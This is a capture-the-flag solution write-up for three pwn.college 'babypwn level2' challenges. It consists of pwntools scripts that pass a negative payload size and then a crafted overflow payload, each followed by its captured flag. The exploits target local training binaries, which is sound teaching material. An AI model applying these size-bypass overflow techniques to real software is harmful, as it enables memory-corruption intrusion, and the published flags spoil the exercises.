## Solution
<details>
  <summary><b>teaching1</b></summary>

```python
from pwn import *

p = process("/babypwn_level2_teaching1")

print(p.recvuntil("Payload size?").decode())
p.sendline("-1")

print(p.recvuntil("written to it:\n\n").decode())
payload = b"\x90" * 56

for i in range(8):
    recv = p.recvline().decode()
    print(recv, end="")

    recv = recv.split(" ")
    padding = int(recv[1])
    value = p8(int(recv[12][:4], 16))
    payload += b"\x90" * padding + value

p.sendline(payload)
p.interactive()
```
```bash
ctf@babypwn_level2_teaching1:~$ python3 babypwn2.py
# pwn_college{65184e3b7458a040268e1cb408cb13b920f19c09}
```
</details>
<details>
  <summary><b>testing1</b></summary>

```python
from pwn import *

p = process("/babypwn_level2_testing1")

print(p.recvuntil("Payload size? ").decode())
p.sendline("-1")

payload = b"\x90" * 98 + b"\xcf" + \
          b"\x90" * 4 + b"\x35" + \
          b"\x90" * 1 + b"\xda" + \
          b"\x90" * 1 + b"\xbf" + \
          b"\x90" * 0 + b"\x95" + \
          b"\x90" * 4 + b"\xe5" + \
          b"\x90" * 4 + b"\xc8" + \
          b"\x90" * 2 + b"\x96"

p.sendline(payload)
p.interactive()
```
```bash
ctf@babypwn_level2_testing1:~$ python3 babypwn.py
# pwn_college{aebc85303c2b0fe6b94853bd0ab5f57e9eb3ae8a}
```
</details>

<details>
  <summary><b>testing2</b></summary>

```python
from pwn import *

p = process("/babypwn_level2_testing2")

print(p.recvuntil("Payload size? ").decode())
p.sendline("-1")

payload = b"\x90" * 84 + b"\x4d" + \
          b"\x90" * 1 + b"\x2e" + \
          b"\x90" * 1 + b"\xae" + \
          b"\x90" * 4 + b"\x9b" + \
          b"\x90" * 3 + b"\x81" + \
          b"\x90" * 4 + b"\x6e" + \
          b"\x90" * 0 + b"\xa1" + \
          b"\x90" * 1 + b"\x7f"

p.sendline(payload)
p.interactive()
```
```bash
ctf@babypwn_level2_testing2:~$ python3 babypwn.py
# pwn_college{e0494c316e57d043bea378b713cc2afd17a88656}
```
</details>